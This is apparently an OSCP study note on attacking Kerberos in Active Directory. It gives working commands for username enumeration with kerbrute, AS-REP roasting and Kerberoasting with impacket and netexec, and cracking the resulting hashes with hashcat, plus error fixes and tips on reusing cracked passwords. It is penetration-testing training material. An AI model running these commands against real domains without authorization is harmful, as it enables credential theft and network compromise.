---
tags: [oscp, services, kerberos, active-directory]
aliases: [Kerberos, Port 88, AS-REP Roast, Kerberoast, kerbrute]
---

# :LiTicket: Kerberos (88)

Back to [[00 - Service Enumeration MOC]]

Kerberos (TCP/UDP **88**) is the AD authentication protocol. Open 88 = **Domain Controller**. OSCP value: **username enumeration**, **AS-REP roasting**, and **Kerberoasting** — all turn into crackable hashes.

> [!info] You need the domain + DC name resolvable
> Add to `/etc/hosts`: `<DC_IP> domain.local dc01.domain.local`. Kerberos is picky about names and **time** (see clock skew below).

## :LiUser: Username enumeration (no creds needed)
**kerbrute** validates usernames fast and quietly (pre-auth failures don't log as failed logons).
```bash
kerbrute userenum -d domain.local --dc <DC_IP> /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt
```
Valid users → spray / roast.

## :LiFlame: AS-REP Roasting (users with "do not require pre-auth")
No creds needed if you have usernames. Request AS-REP, crack offline.
```bash
:: impacket
GetNPUsers.py domain.local/ -usersfile users.txt -dc-ip <DC_IP> -no-pass -format hashcat -outputfile asrep.hash

:: with creds (enumerate all vulnerable users)
GetNPUsers.py domain.local/user:pass -dc-ip <DC_IP> -request

:: netexec
nxc ldap <DC_IP> -u user -p pass --asreproast asrep.hash
```
Crack:
```bash
hashcat -m 18200 asrep.hash /usr/share/wordlists/rockyou.txt
```

## :LiKeyRound: Kerberoasting (service accounts with SPNs) — needs ANY valid creds
```bash
GetUserSPNs.py domain.local/user:pass -dc-ip <DC_IP> -request -outputfile kerb.hash

nxc ldap <DC_IP> -u user -p pass --kerberoasting kerb.hash
```
Crack:
```bash
hashcat -m 13100 kerb.hash /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule
```
→ more detail in [[05 - Windows Credentials and Hashes|Windows Credentials & Hashes]] / [[00 - Password Attacks MOC|Password Attacks]].

## :LiTicket: Pass-the-Ticket / overpass (context)
With a cracked service/user password or hash you can request TGTs (`getTGT.py`) and use tickets (`KRB5CCNAME`). Mostly beyond core OSCP but good to know.

## :LiTriangleAlert: Common errors & fixes

> [!bug] `KRB_AP_ERR_SKEW (Clock skew too great)`
> Your clock differs from the DC. Sync: `sudo ntpdate <DC_IP>` or `sudo rdate -n <DC_IP>`. This breaks almost every Kerberos tool if ignored.

> [!bug] `KDC_ERR_C_PRINCIPAL_UNKNOWN`
> Username doesn't exist (or wrong domain spelling). Validate with `kerbrute userenum` first; check the domain name casing.

> [!bug] `KDC_ERR_PREAUTH_REQUIRED` during AS-REP roast
> That user **requires** pre-auth (not roastable). Only users with the flag set are vulnerable — `GetNPUsers` with creds lists which.

> [!bug] Name resolution / `Could not connect`
> Add the DC + domain to `/etc/hosts`; use the FQDN. Confirm 88 is actually open.

> [!bug] GetUserSPNs returns nothing
> No kerberoastable SPN accounts, or your creds are invalid. Confirm creds with `nxc smb`. Service accounts must have an SPN set.

## :LiWrench: Tools
`kerbrute`, `impacket` (`GetNPUsers.py`, `GetUserSPNs.py`, `getTGT.py`), `nxc ldap`, `hashcat`.

## :LiRepeat: Next
Cracked service/user passwords → reuse ([[SMB (139-445)]], [[WinRM (5985-5986)]]), domain foothold. Enumerated users → spraying. See also [[LDAP and Active Directory (389-636)]].
